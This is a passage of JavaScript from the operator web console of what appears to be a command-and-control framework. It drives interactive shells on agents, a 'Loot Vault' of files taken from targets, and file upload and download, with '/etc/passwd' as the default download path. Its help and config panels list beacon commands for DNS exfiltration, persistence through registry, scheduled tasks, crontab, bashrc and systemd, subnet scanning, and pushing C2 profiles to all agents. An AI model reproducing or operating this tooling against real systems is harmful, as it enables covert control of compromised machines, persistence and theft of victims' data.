      + 'The beacon\'s interval is not changed.</p>';
  }
  if(state.state === "closing"){
    return strip + '<p>The shutdown is queued and takes effect at the next '
      + 'check-in. Until the agent confirms it, this says <b>closing</b> '
      + 'and not closed.</p>';
  }
  if(state.state === "closed"){
    // What remains. The transcript's directory only when the session was
    // actually recorded: a path with no file at the end of it is worse
    // than no path, and `transcript_dir` is reported whether or not
    // anything was written to it.
    let left = '';
    if(state.duration !== null && state.duration !== undefined){
      left += '<p>The session lasted <b>' + esc(state.duration)
        + 's</b>.</p>';
    }
    // Why it ended, when the end had one to give. A refused close comes
    // back with the server's own sentence and `opshellEndSession` parks it
    // on `opshellLast`, which the poll folds in here: on a card that was
    // parked, this is the only place that sentence survives, because the
    // terminal it was written into is disposed by the same tick that draws
    // this. Only when there is one -- an ordinary `exit` has nothing to
    // explain -- and not when the strip above has already said it, which
    // happens when the server's `reason` is the same sentence.
    if(state.why && state.why !== state.reason){
      left += '<p class="loot-empty">' + esc(state.why) + '</p>';
    }
    if(state.recording && state.transcript_dir){
      left += '<p class="loot-empty">Its transcript is in <code>'
        + esc(state.transcript_dir) + '</code> on the team server.</p>';
    }
    return strip + left + opshellPicker(state);
  }
  return strip + opshellPicker(state);
}

async function opshellOpen(ev){
  // A double-click took two claims, and the first was orphaned: the
  // operator's next close then answered "not the last", so no stop was
  // queued until the orphan lapsed.
  const button = ev && ev.currentTarget;
  if(button){
    if(button.disabled) return;
    button.disabled = true;
  }
  const pick = document.getElementById("opshell-agent");
  const agent = pick ? pick.value : null;
  const refused = document.getElementById("opshell-refused");
  const refuse = why => {
    if(!refused) return;
    refused.classList.add("opshell-note");
    refused.innerHTML = '<p class="loot-empty">' + esc(why) + '</p>';
  };
  const clear = () => {
    if(!refused) return;
    refused.classList.remove("opshell-note");
    refused.innerHTML = "";
  };
  // Taken back first, for the reason `opshellLast` is below: this is a new
  // attempt, and what the last one was refused with is no longer the
  // answer. First and not beside that line, because a 401 returns before
  // it. Not on a timer -- the operator reads at their own pace, and the
  // next press is what makes it stale.
  clear();
  // A list showing its placeholder names nothing, and posting `{}` would
  // let the server fall back to whatever designation exists *now* -- one
  // another tab could have written since this view was drawn. No list at
  // all is Attach, which names nothing on purpose and is left alone.
  if(pick && !agent){ refuse("choose a device first"); return false; }
  // Raw fetch and `r.ok`, the pattern `drawListeners` already uses, not
  // `api()`: that helper throws only on 401, so a 404 ("no such agent") or
  // a 409 ("the tunnel server would not start: ...") resolved normally,
  // `answer.session` was undefined, and the catch never ran. The button
  // did nothing and the server's carefully worded reason was discarded --
  // which is the one thing this interface is not allowed to do.
  let r, answer;
  try {
    r = await fetch("/api/opshell/open", {method:"POST", headers:H(),
      body: JSON.stringify(agent ? {agent} : {})});
    answer = await r.json();
  } catch(e) { refuse(String((e && e.message) || e)); return false; }
  if(r.status === 401){ tokenRejected(); return false; }
  if(!r.ok || !answer || answer.error){
    refuse((answer && answer.error
            ? answer.error + (answer.refused ? ": " + answer.refused : "")
            : "") || ("the server refused this: HTTP " + r.status));
    return false;
  }
  // Above the `if`, and not inside it: the operator picked a device and
  // pressed Open, so what the last session on another device lasted is no
  // longer theirs to be shown. Driven when it was inside: end a session on
  // one device, pick a second, press Open with that channel down so no
  // session comes back, and the card drew the new device's name beside
  // "The session lasted 92s".
  opshellLast = null;
  if(answer.session){
    if(!document.getElementById("opshell-body")){
      // The view went away while this was in flight. Adopting the session
      // now would leave the claim held by a page that no longer exists,
      // and the channel would come down only via the lapse four minutes
      // later. Hand it straight back instead.
      opshellSession = answer.session;
      await opshellEndSession();
      return false;
    }
    opshellSession = answer.session;
    opshellRemember(answer.session);
    // Nothing typed before this session existed belongs inside it.
    opshellKeys = "";
  }
  return true;
}

async function opshellEndAfterAttach(ev){
  // The button used to call `opshellEndSession` directly, and that branch
  // is drawn precisely when there is no session -- so it returned false
  // before aborting or posting anything, and the button promised a
  // shutdown it never queued. The claim has to exist before it can be
  // given back: `/open` adopts the live channel without queueing a second
  // start, and the close that follows runs through `decide_stop` like
  // every other one. A channel this view did not raise comes back from
  // there with the server's own refusal, which is the sentence the
  // operator needs rather than a silent nothing.
  if(await opshellOpen(ev) === false) return;
  await opshellEndSession();
}

function opshellDropRest(text){
  // One place for "this batch failed", because the thing that matters is
  // not the message -- it is the line below it.
  //
  // Everything typed while the failing batch was in flight goes with it.
  // The shape before the atomic rewrite had this, under its own comment,
  // and the rewrite deleted the line **and the test that named it**: a
  // 502 comes from a `sendall` with a fifteen-second timeout, so fifteen
  // seconds of typing -- Enters included -- accumulated and was then
  // delivered without the batch it belonged to. Reproduced as `rm -rf /`
  // and an Enter typed mid-flight: the Enter went out alone.
  const pending = opshellKeys.length;
  opshellKeys = "";
  opshellSay(text + (pending
    ? " Anything typed since has been dropped too, so no part of a command "
      + "can arrive without the rest of it."
    : ""));
}

function opshellClean(text){
  // Text made safe to write into a terminal. A terminal is not markup:
  // `esc()` would print `&amp;` and still let an escape sequence through,
  // so what goes is every C0 control, DEL and C1 control -- the characters
  // a terminal acts on -- and the zero-width and bidi format characters,
  // which act on nothing but let a text hide or reorder what stands beside
  // it. Each run becomes one space. Nothing is cut here: `opshellSay`
  // applies this to whole sentences the page wrote, and the last of those
  // is often the one that matters.
  return String(text == null ? "" : text)
    .replace(/[\u0000-\u001f\u007f-\u009f\u200b-\u200f\u202a-\u202e\u2060-\u2069\ufeff]+/g, " ")
    .trim();
}

function opshellPlain(text){
  // Text that came from the machine, the server or an exception: made
  // clean, and what is left cut at 200 characters, so no host or reason
  // can push the sentence it is written into off the screen. Applied where
  // such a fragment is interpolated, not to the sentence around it -- cut
  // there, the 502 note lost its warning that later keystrokes were
  // dropped. Every writer into the terminal that can carry such text goes
  // through `opshellClean`, and the fragment itself through this; only the
  // page's fixed lines and the shell's own bytes go through neither.
  const plain = opshellClean(text);
  if(plain.length <= 200) return plain;
  return plain.slice(0, 199).replace(/[\ud800-\udbff]$/, "").trim() + "\u2026";
}

function opshellSay(text){
  // Out of band, in the terminal, where the operator is looking. The dim
  // sequence is what this view already uses for its own notes, so it
  // cannot be mistaken for something the shell printed. This is the one
  // door for every note, and its callers pass server messages, exception
  // text and the machine's own `reason`, so the text is made clean here and
  // not at each of those call sites. Cut it is not: each caller cuts the
  // fragment it interpolates with `opshellPlain`, and the page's own words
  // around it arrive whole.
  if(opshellTerm) opshellTerm.writeln("\r\n\x1b[2m-- " + opshellClean(text)
    + " --\x1b[0m");
}

function opshellB64(text){
  // TextEncoder rather than `btoa(unescape(encodeURIComponent(s)))`: the
  // old spelling works for UTF-8 but leans on a function that has been
  // deprecated for years.
  const bytes = new TextEncoder().encode(text);
  let out = "";
  for(const b of bytes) out += String.fromCharCode(b);
  return btoa(out);
}

//: The most base64 one `/keys` request may carry -- the server's own
//: ceiling, in the server's own units. The client used to slice 131072
//: UTF-16 code units against a server counting base64 of UTF-8, so 200000
//: accented characters made a 349528-character body: refused, and under
//: the old splitting rule the rest of the paste was discarded with it.
const OPSHELL_KEYS_CEILING = 256 * 1024;

async function opshellFlushKeys(){
  // One POST in flight at a time, carrying everything that accumulated
  // while the last one was flying -- and **whole or not at all**.
  //
  // This is the fourth shape of this function, and the first three each
  // added a failure mode rather than removing one:
  //
  //   1. one POST per keystroke: independent requests over six parallel
  //      connections can complete out of order, which in a terminal is
  //      transposed characters;
  //   2. coalesced: a refused batch vanished with no echo and no message;
  //   3. coalesced with the batch put back: an unbounded buffer that was
  //      reported as "still waiting" for ever, and would have replayed
  //      into a root shell as one batch if the cause cleared;
  //   4. coalesced, dropped on refusal, split when oversized: a split that
  //      failed part way **delivered a prefix** -- measured, 262144 bytes
  //      of a pasted script executed while the view said nothing had been
  //      delivered and told the operator to type it again.
  //
  // The lesson of the fourth is that a terminal cannot express partial
  // delivery, so this does not try. No splitting, so there is no prefix to
  // half-deliver. No retry, so there is nothing to duplicate -- a rejected
  // request may well have been delivered, and `/keys` has no idempotency
  // of any kind, so re-sending `reboot\r` is not a recovery. What is left
  // is one honest sentence in each case.
  if(opshellFlushing) return;
  opshellFlushing = true;
  try {
    while(opshellKeys && opshellSession){
      const batch = opshellKeys;
      opshellKeys = "";
      const encoded = opshellB64(batch);
      if(encoded.length > OPSHELL_KEYS_CEILING){
        // Refused here, before anything is sent, and measured in the
        // units the route measures. Splitting is what produced the
        // partial-delivery defect; letting the server refuse it would
        // produce the same loss one round trip later.
        opshellSay("that paste is too large to send in one piece: "
                   + batch.length + " characters, and about "
                   + Math.floor(OPSHELL_KEYS_CEILING * 3 / 4 / 1024)
                   + " KB of text is the most one request may carry. "
                   + "Nothing was sent. Send it in smaller pieces, or put "
                   + "the file on the host another way.");
        continue;
      }
      let r;
      try {
        r = await fetch("/api/opshell/keys", {method:"POST", headers:H(),
          body: JSON.stringify({session: opshellSession, data: encoded})});
      } catch(e) {
        // Honest about the one thing nobody can know here: a rejected
        // request may have reached the shell before the connection broke.
        opshellDropRest("those keystrokes may or may not have reached the "
                        + "shell (" + opshellPlain((e && e.message) || e)
                        + "). Nothing "
                        + "was sent again -- check the session before "
                        + "retyping.");
        return;
      }
      if(!r.ok){
        // Every field the route sends: a 409 for a bridge that was never
        // accepted carries `refused` and a `detail` saying where the
        // reason is ("its reason is on the stream"), and printing only the
        // status threw away the sentence that tells the operator where to
        // look.
        let said = "";
        try {
          const body = (await r.json()) || {};
          said = [body.error, body.refused, body.detail]
            .filter(Boolean).join(" -- ");
        } catch(e) {}
        // 5xx is the one shape that means a write was *attempted*: the
        // route answers 502 only when the bridge was accepted and
        // `sendall` raised, and a `sendall` that times out mid-write has
        // already put bytes on the wire and cannot say how many. Claiming
        // nothing arrived there is the same false assurance this whole
        // path was rewritten to remove.
        const attempted = r.status >= 500;
        opshellDropRest("those keystrokes were not delivered (HTTP "
          + r.status + (said ? ": " + opshellPlain(said) : "") + "). "
          + (attempted
             ? "Some of them may already have reached the shell -- check "
               + "the session before retyping."
               : "Nothing reached the shell."));
        return;
      }
    }
  } finally { opshellFlushing = false; }
}

// The font stack as a list of names, for the terminal and for the probe alike.
// Not `var(--mono)`: the vendored xterm prefers an OffscreenCanvas strategy
// that measures with `ctx.font = "12px " + fontFamily`, and a canvas cannot
// resolve a custom property, so the assignment is ignored and the cell is
// measured in the canvas's default 10px sans-serif. Resolved here once and
// handed to both, the two agree whichever strategy the library picks. An
// empty answer -- a stylesheet that failed to load -- is the literal stack,
// not an empty font name. It is the same stack `:root{--mono}` declares, and
// a test holds the two together.
function opshellFont(){
  const stack = (getComputedStyle(document.body).getPropertyValue("--mono")
                 || "").trim();
  return stack || "'Cascadia Code','Fira Code','JetBrains Mono',"
    + "'Courier New',monospace";
}

// The terminal's size, in columns and rows, from the room the card has.
//
// Measured once, here, and never again: the pair rides the bridge's first
// line (opshell.py: `<password> <cols>x<rows>`), the port clamps it and
// holds it "fixed for good", and none of the five routes resizes. A window
// resized after this does not change the terminal, so there is no resize
// handler to look for.
//
// That makes a wrong answer permanent, so a host with no box -- a card that
// is still display:none, which a reload whose first poll failed reaches --
// is not measured at all: it gets the server's own default, and the strip
// says that size, which is what it is. The floor is on this side because
// the server clamps 0 to 1 and the operator would get a one-column terminal
// with no explanation.
function opshellMeasure(host, font){
  const fallback = [120, 40];
  font = font || opshellFont();
  opshellUnfitted = "";
  const room = host.getBoundingClientRect();
  if(!(room.width > 0) || !(room.height > 0)){
    opshellUnfitted = "the card gave it no room when this session attached "
      + "(hidden, or a window too small), so this session keeps that size; "
      + "one opened with the card open on a normal window is fitted to it";
    return fallback;
  }
  // Measured the way xterm measures its own cell: an inline-block, whose
  // rect height is the line box and not the font's content area, holding a
  // run of 32 characters whose width is divided back down, so a fractional
  // advance is not rounded away on one glyph. It has to be in the page to
  // have a size, so it is appended, read and taken out again. Family and
  // size are the Terminal's own, in `opshellAttach`; a test holds them
  // together.
  const RUN = 32;
  const probe = document.createElement("span");
  probe.style.display = "inline-block";
  probe.style.position = "absolute";
  probe.style.left = "-9999px";
  probe.style.visibility = "hidden";
  probe.style.whiteSpace = "pre";
  probe.style.lineHeight = "normal";
  probe.style.fontFamily = font;
  probe.style.fontSize = "12px";
  probe.textContent = "W".repeat(RUN);
  document.body.appendChild(probe);
  let cell;
  try { cell = probe.getBoundingClientRect(); } finally { probe.remove(); }
  if(!(cell.width > 0) || !(cell.height > 0)){
    opshellUnfitted = "the page could not measure a character of its font, "
      + "so this session keeps that size";
    return fallback;
  }
  // Floor, never round: a sub-pixel error may cost a column and may not
  // make the terminal wide enough to sit outside the host.
  const fit = (space, size, least) =>
    Math.min(1000, Math.max(least, Math.floor(space / size)));
  return [fit(room.width, cell.width / RUN, 20),
          fit(room.height, cell.height, 5)];
}

async function opshellAttach(state){
  const host = document.getElementById("opshell-term");
  if(!host || typeof Terminal === "undefined") return;
  opshellAttached = true;
  opshellStarted = Date.now();
  const font = opshellFont();
  const [cols, rows] = opshellMeasure(host, font);
  opshellTerm = new Terminal({cols, rows, cursorBlink:true,
                              fontFamily:font, fontSize:12});
  opshellTerm.open(host);
  // States what the machine reported about history and nothing more: "off"
  // is held by a generated startup file, "weak" is the fallback the host's
  // startup files run after -- and on macOS `/etc/zshrc` sets `HISTFILE`
  // unconditionally, so there it is recorded, which is why the line says
  // "may well be" and not "may" -- and anything else -- no row for this
  // channel, or a relay too old to carry the field -- is not mentioned.
  // The reason, the host and the target are text the machine reported and
  // this is a terminal, not markup, so they go through `opshellPlain`.
  const guard = state.history === "off" ? "history is off in this session"
    : state.history === "weak"
      ? "history is not guaranteed off in this session"
      : "";
  const why = state.history === "weak"
    ? opshellPlain(state.history_detail)
    : "";
  const guardLine = !why ? guard : guard + " (" + why + "): it may well be "
    + "recorded: the host's startup files run after our HISTFILE, and on "
    + "macOS /etc/zshrc sets its own";
  opshellTerm.writeln("\x1b[2m-- live on "
    + (opshellPlain(state.host) || opshellPlain(state.target) || "?")
    + (guardLine ? " \u00b7 " + guardLine : "") + " \u00b7 " + cols + "x" + rows
    + ", fixed for this session --\x1b[0m");
  if(opshellUnfitted){
    // Said once, here, because this is the only moment the size is chosen.
    opshellTerm.writeln("\x1b[2m-- not fitted to the card: " + opshellUnfitted
      + " --\x1b[0m");
  }
  if(opshellFresh){
    // Said once, beside the line above, on a session the page picked back
    // up after a reload. The shell is not the one that was there: the
    // bridge's connection *is* the shell, so closing the stream killed the
    // pty -- measured, pid 75 to 78, /etc back to /, a set variable gone.
    // Reconnecting silently would leave the operator reading a prompt and
    // believing their work was still behind it.
    opshellFresh = false;
    opshellTerm.writeln("\x1b[2m-- a new shell. The previous session ended "
      + "with the page that held it: its directory, variables and "
      + "processes are gone --\x1b[0m");
  }
  opshellTerm.onData(d => { opshellKeys += d; opshellFlushKeys(); });
  // fetch and a ReadableStream, not EventSource: this socket
  // authenticates by Authorization header only and a token in a URL is
  // forbidden by a test, so EventSource cannot be used here at all.
  let res;
  opshellAbort = new AbortController();
  try {
    res = await fetch("/api/opshell/stream?session="
      + encodeURIComponent(opshellSession) + "&cols=" + cols + "&rows=" + rows,
      {headers: H(), signal: opshellAbort.signal});
  } catch(e) {
    if(opshellTerm){
      opshellTerm.writeln("\r\n\x1b[2m-- the stream failed ("
        + opshellPlain((e && e.message) || e) + ") --\x1b[0m");
    }
    await opshellEndSession();
    return;
  }
  if(!res.ok || !res.body){
    // The end of the session, not a state to sit in. The first version
    // wrote the line and returned with `opshellAttached` and
    // `opshellSession` still set and no reader loop to clear them -- so
    // every keystroke after that got 404, and the claim was held until the
    // lapse four minutes later.
    if(opshellTerm){
      opshellTerm.writeln("\r\n\x1b[2m-- the shell port refused this "
        + "session (HTTP " + res.status + ") --\x1b[0m");
    }
    await opshellEndSession();
    return;
  }
  const reader = res.body.getReader();
  for(;;){
    let step;
    try { step = await reader.read(); } catch(e) { break; }
    if(step.done) break;
    // The terminal is gone when the view was torn down under this loop.
    // Without the guard the first chunk after that threw a TypeError
    // outside the try, the promise rejected unhandled, and the close
    // below never ran.
    if(!opshellTerm) return;
    opshellTerm.write(step.value);
  }
  if(opshellTerm) opshellTerm.writeln("\r\n\x1b[2m-- session ended --\x1b[0m");
  await opshellEndSession();
}

async function showLootViewer(){
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel";
  panel.innerHTML = '<h2>'+ico("gem")+' Loot Vault</h2><div class="loot-loading">Loading...</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
  try {
    const items = await api("/api/loot");
    if(!items.length){
      panel.innerHTML = '<h2>'+ico("gem")+' Loot Vault</h2><p class="loot-empty">No loot collected yet. Use the file browser to loot directories.</p>';
      return;
    }
    let html = '<h2>'+ico("gem")+' Loot Vault</h2><button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">'+ico("close")+'</button><div class="loot-list">';
    items.forEach(item => {
      const sizeStr = item.size > 1048576 ? (item.size/1048576).toFixed(1)+" MB" : (item.size/1024).toFixed(1)+" KB";
      const icon = ico(item.filename.endsWith(".zip") ? "archive" : "doc");
      const dlUrl = "/api/loot/"+encodeURIComponent(item.agent_id)+"/"+encodeURIComponent(item.filename);
      html += '<div class="loot-item">'
        + '<span class="loot-ico">'+icon+'</span>'
        + '<div class="loot-info">'
        + '<a class="loot-name" href="#" data-loot-url="'+esc(dlUrl)+'" data-loot-name="'+esc(item.filename)+'">'+esc(item.filename)+'</a>'
        + '<span class="loot-meta">'+esc(item.agent_id)+' &middot; '+sizeStr+(item.type==="download"?" &middot; download":"")+'</span>'
        + '</div>'
        + '<button class="loot-dl" data-loot-url="'+esc(dlUrl)+'" data-loot-name="'+esc(item.filename)+'" title="Download">'+ico("download")+'</button>'
        + '</div>';
    });
    html += '</div>';
    panel.innerHTML = html;
    // The same shape as the file browser's, and for the same reason. A
    // loot file's name is flattened to [A-Za-z0-9._-] when it is written,
    // so this list was reachable only through a file written before that
    // change -- but "only reachable through old data" is not a property
    // worth keeping when the fix is one listener.
    panel.querySelectorAll("[data-loot-url]").forEach(el => {
      el.onclick = ev => {
        ev.preventDefault();
        lootSave(el.dataset.lootUrl, el.dataset.lootName);
      };
    });
  } catch(e) {
    panel.innerHTML = '<h2>'+ico("gem")+' Loot Vault</h2><p class="loot-empty">Error loading loot: '+esc(e.message)+'</p>';
  }
}

async function lootSave(url, filename){
  if(!storedToken()) return;
  try {
    const r = await fetch(url, {headers:H()});
    if(r.status === 401){ tokenRejected(); return; }
    if(!r.ok){ toast("warn","Loot","Download failed: "+r.status,3000); return; }
    const blob = await r.blob();
    const a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = filename;
    a.click();
    URL.revokeObjectURL(a.href);
  } catch(e){ toast("warn","Loot","Download error: "+e.message,3000); }
}

function fbUpdateTree(){
  const tree = document.getElementById("fb-tree");
  if(!tree) return;
  const dirs = fbData.filter(e => e.is_dir).sort((a,b) => a.name.localeCompare(b.name));
  fbTreeDirs[fbPath] = dirs.map(d => d.name);
  let html = '<div class="fb-tree-node'+(fbPath==="/"?" active":"")+'" data-fb-act="open" data-fb-path="/">'
    +'<span class="t-ico">'+ico("display")+'</span><span class="t-name">/</span></div>';
  html += fbBuildTreeHTML("/", 0);
  tree.innerHTML = html;
  fbBindActions(tree);
}

function fbBuildTreeHTML(path, depth){
  if(depth > 6) return "";
  const children = fbTreeDirs[path];
  if(!children) return "";
  let html = '<div class="fb-tree-children">';
  children.forEach(name => {
    const full = path.endsWith("/") ? path+name : path+"/"+name;
    const isActive = fbPath === full;
    const hasChildren = fbTreeDirs[full];
    html += '<div class="fb-tree-node'+(isActive?" active":"")+'" data-fb-act="open" data-fb-path="'+esc(full)+'">'
      +'<span class="t-ico">'+ico(hasChildren?"folder-open":"folder")+'</span>'
      +'<span class="t-name">'+esc(name)+'</span></div>';
    if(hasChildren) html += fbBuildTreeHTML(full, depth+1);
  });
  html += '</div>';
  return html;
}

function parentDir(p){
  const parts = p.replace(/\/$/,"").split("/");
  parts.pop();
  return parts.join("/") || "/";
}

function fbUploadClick(){
  const fi = document.createElement("input");
  fi.type = "file";
  fi.multiple = true;
  fi.onchange = () => fbDropUpload(fi.files);
  fi.click();
}

async function fbDropUpload(files){
  if(!selectedAgent || !files.length) return;
  for(const file of files){
    const buf = await file.arrayBuffer();
    const bytes = new Uint8Array(buf);
    let b64 = "";
    const chunk = 8192;
    for(let i=0;i<bytes.length;i+=chunk){
      b64 += String.fromCharCode.apply(null, bytes.subarray(i, i+chunk));
    }
    b64 = btoa(b64);
    const dest = fbPath.endsWith("/") ? fbPath+file.name : fbPath+"/"+file.name;
    await api("/api/agents/"+selectedAgent+"/task",{
      method:"POST", body:JSON.stringify({cmd:"upload", args:dest, data:b64})
    });
  }
  const zone = document.getElementById("fb-drop");
  if(zone) zone.innerHTML = ico("check")+" "+files.length+" file"+(files.length>1?"s":"")+" queued for upload";
  pollHistory(selectedAgent);
  setTimeout(() => fbLoadDir(fbPath), 4000);
}

function fbDownloadFile(path){
  if(!selectedAgent) return;
  quickCmd("download", path, "Download: "+path.split("/").pop());
}

// ── Upload ──
function triggerUpload(){
  if(!selectedAgent) return;
  const remotePath = prompt("Remote path to write file to:", "/tmp/");
  if(!remotePath) return;
  const fileInput = document.createElement("input");
  fileInput.type = "file";
  fileInput.onchange = async () => {
    const file = fileInput.files[0];
    if(!file) return;
    const buf = await file.arrayBuffer();
    const bytes = new Uint8Array(buf);
    let b64 = "";
    const chunk = 8192;
    for(let i=0;i<bytes.length;i+=chunk){
      b64 += String.fromCharCode.apply(null, bytes.subarray(i, i+chunk));
    }
    b64 = btoa(b64);
    const dest = remotePath.endsWith("/") ? remotePath+file.name : remotePath;
    await api("/api/agents/"+selectedAgent+"/task",{
      method:"POST", body:JSON.stringify({cmd:"upload", args:dest, data:b64})
    });
    pollHistory(selectedAgent);
  };
  fileInput.click();
}

// ── Download ──
function promptDownload(){
  if(!selectedAgent) return;
  const path = prompt("Remote file path to download:", "/etc/passwd");
  if(!path) return;
  quickCmd("download", path);
}

// ── Help ──
function showHelp(){
  openPanel("Help", `
    <div class="t-info">━━━ Available commands ━━━</div>
    <div class="t-output">  shell &lt;cmd&gt;       Execute shell command</div>
    <div class="t-output">  ls &lt;path&gt;         List directory</div>
    <div class="t-output">  cat &lt;path&gt;        Read file contents</div>
    <div class="t-output">  pwd               Print working directory</div>
    <div class="t-output">  cd &lt;path&gt;         Change directory</div>
    <div class="t-output">  cp &lt;src&gt; &lt;dst&gt;    Copy file</div>
    <div class="t-output">  mv &lt;src&gt; &lt;dst&gt;    Move/rename file</div>
    <div class="t-output">  rm &lt;path&gt;         Remove file/directory</div>
    <div class="t-output">  mkdir &lt;path&gt;      Create directory</div>
    <div class="t-output">  chmod &lt;mode&gt; &lt;f&gt;  Change permissions</div>
    <div class="t-output">  write &lt;path&gt;      Write text to file (via data)</div>
    <div class="t-output">  upload &lt;path&gt;     Upload file to agent</div>
    <div class="t-output">  download &lt;path&gt;   Download file from agent</div>
    <div class="t-output">  exfil &lt;path&gt;      Exfiltrate file via DNS</div>
    <div class="t-output">  sleep &lt;s&gt; &lt;j%&gt;    Set beacon interval + jitter</div>
    <div class="t-output">  persist &lt;method&gt;  Install persistence (auto/registry/startup/schtask/crontab/bashrc/systemd)</div>
    <div class="t-output">  unpersist &lt;method&gt; Remove persistence</div>
    <div class="t-output">  netscan [subnet]  Scan /24 subnet for hosts</div>
    <div class="t-output">  arptable          Show ARP neighbor table</div>
    <div class="t-output">  kill              Terminate beacon</div>
    <div class="t-info">━━━━━━━━━━━━━━━━━━━━━━━━</div>
  `);
}

// ── Beacon config panel ──
async function showBeaconConfig(){
  if(!selectedAgent) return;
  const info = await api("/api/agents/"+selectedAgent);
  const curInterval = info.interval || 5;
  openPanel("Beacon Config", `
    <div style="padding:4px 0">
      <div class="t-info" style="margin-bottom:12px">${ico('gear')} Sleep / Jitter</div>
      <div style="display:flex;gap:10px;align-items:center;margin-bottom:8px">
        <label style="color:var(--text2);font-size:12px;width:70px">Interval</label>
        <input id="cfg-interval" type="number" min="1" max="86400" value="${esc(curInterval)}"
          style="width:80px;background:var(--sunken);border:1px solid var(--border);border-radius:4px;padding:6px 10px;color:var(--text);font-family:var(--mono);font-size:13px">
        <span style="color:var(--text2);font-size:12px">seconds</span>
      </div>
      <div style="display:flex;gap:10px;align-items:center;margin-bottom:8px">
        <label style="color:var(--text2);font-size:12px;width:70px">Jitter</label>
        <input id="cfg-jitter" type="range" min="0" max="90" value="10" style="flex:1"
          oninput="document.getElementById('cfg-jitter-val').textContent=this.value+'%'">
        <span id="cfg-jitter-val" style="color:var(--text);font-size:12px;width:36px">10%</span>
      </div>
      <button onclick="applySleepConfig()" style="margin-top:4px;padding:8px 20px;background:var(--red-dim);color:#fff;border:none;border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">Apply Sleep</button>
      <div style="margin-top:24px">
        <div class="t-info" style="margin-bottom:12px">${ico('lock')} Persistence</div>
        <div style="color:var(--text2);font-size:11px;margin-bottom:10px">Install autostart persistence on the target. Method is auto-detected based on OS if set to auto.</div>
        <div style="display:flex;gap:10px;align-items:center;margin-bottom:8px">
          <label style="color:var(--text2);font-size:12px;width:70px">Method</label>
          <select id="cfg-persist-method" style="flex:1;background:var(--sunken);border:1px solid var(--border);border-radius:4px;padding:6px 10px;color:var(--text);font-family:var(--mono);font-size:12px">
            <option value="auto">auto (detect OS)</option>
            <option value="registry">registry (HKCU Run)</option>
            <option value="startup">startup folder (VBS)</option>
            <option value="schtask">scheduled task</option>
            <option value="crontab">crontab @reboot</option>
            <option value="bashrc">.bashrc</option>
            <option value="systemd">systemd user service</option>
          </select>
        </div>
        <div style="display:flex;gap:8px;margin-top:8px">
          <button onclick="applyPersist()" style="padding:8px 20px;background:var(--green-dim);color:#fff;border:none;border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">Install</button>
          <button onclick="removePersist()" style="padding:8px 20px;background:rgba(255,255,255,0.06);color:var(--text);border:1px solid var(--border);border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">Remove</button>
        </div>
      </div>
      <div style="margin-top:24px">
        <div class="t-info" style="margin-bottom:12px">${ico('shield')} C2 Profile</div>
        <div id="cfg-agent-profile" style="margin-bottom:14px"></div>
        <div style="border-top:1px solid rgba(255,255,255,0.06);padding-top:12px;margin-bottom:8px">
          <div style="color:var(--text2);font-size:11px;margin-bottom:8px;font-weight:600">Push New Profile</div>
          <div id="cfg-profile-status" style="font-size:11px;color:var(--text2);margin-bottom:8px"></div>
          <div style="display:flex;gap:10px;align-items:center;margin-bottom:8px">
            <label style="color:var(--text2);font-size:12px;width:70px">Profile</label>
            <select id="cfg-profile-select" style="flex:1;background:var(--sunken);border:1px solid var(--border);border-radius:4px;padding:6px 10px;color:var(--text);font-family:var(--mono);font-size:12px">
              <option value="active">Active server profile</option>
            </select>
          </div>
          <div style="display:flex;gap:8px;margin-top:8px;flex-wrap:wrap">
            <button onclick="pushProfileToAgent()" style="padding:8px 16px;background:rgba(197,134,192,0.15);color:#c586c0;border:1px solid rgba(197,134,192,0.4);border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">${ico('antenna')} Push to this Agent</button>
            <button onclick="pushProfileToAll()" style="padding:8px 16px;background:rgba(255,26,26,0.08);color:var(--red);border:1px solid rgba(255,26,26,0.3);border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">${ico('antenna')} Push to All</button>
            <button onclick="showC2ProfileEditor()" style="padding:8px 16px;background:rgba(255,255,255,0.06);color:var(--text);border:1px solid var(--border);border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">${ico('pencil')} Editor</button>
          </div>
        </div>
      </div>
      <div style="margin-top:24px">
        <div class="t-info" style="margin-bottom:8px">${ico('bomb')} Kill Agent</div>
        <div style="color:var(--text2);font-size:11px;margin-bottom:10px">Terminate the beacon process on the target.</div>
        <button onclick="if(confirm('Kill agent '+selectedAgent+'?'))quickCmd('kill','')" style="padding:8px 20px;background:#661111;color:#ff6666;border:1px solid #882222;border-radius:5px;cursor:pointer;font-size:12px;font-family:var(--sans)">Kill Beacon</button>
      </div>
    </div>
  `);
  // Show agent's current profile from beacon telemetry
  const ap = document.getElementById("cfg-agent-profile");
  if(ap){
    const prof = info.c2_profile;
    if(prof && prof.active){
      const tbl = (label, val) => '<div style="display:flex;gap:6px;padding:2px 0;font-size:11px"><span style="color:var(--text2);min-width:90px">'+esc(label)+'</span><span style="color:var(--text);word-break:break-all">'+esc(String(val))+'</span></div>';
      const tagList = (items, color) => items.map(i => '<span style="display:inline-block;font-size:9px;padding:1px 6px;border-radius:3px;background:rgba('+color+',0.12);color:rgba('+color+',1);margin:1px 2px">'+esc(i)+'</span>').join("");
      let html = '<div style="background:rgba(197,134,192,0.06);border:1px solid rgba(197,134,192,0.2);border-radius:6px;padding:10px 12px">';
      html += '<div style="font-size:11px;font-weight:600;color:#c586c0;margin-bottom:6px">'+ico("check")+' Agent Profile Active</div>';
      if(prof.useragent) html += tbl("User-Agent", prof.useragent);
      html += tbl("Interval", prof.interval+"s");
      html += tbl("Jitter", prof.jitter+"%");
      if(prof.get_uris && prof.get_uris.length){
        html += '<div style="padding:4px 0 2px;font-size:10px;color:var(--text2);font-weight:600">GET URIs</div>';
        html += tagList(prof.get_uris, "86,156,198");
      }
      if(prof.post_uris && prof.post_uris.length){
        html += '<div style="padding:4px 0 2px;font-size:10px;color:var(--text2);font-weight:600">POST URIs</div>';
        html += tagList(prof.post_uris, "206,145,120");
      }
      if(prof.get_headers && prof.get_headers.length){
        html += '<div style="padding:4px 0 2px;font-size:10px;color:var(--text2);font-weight:600">GET Headers</div>';
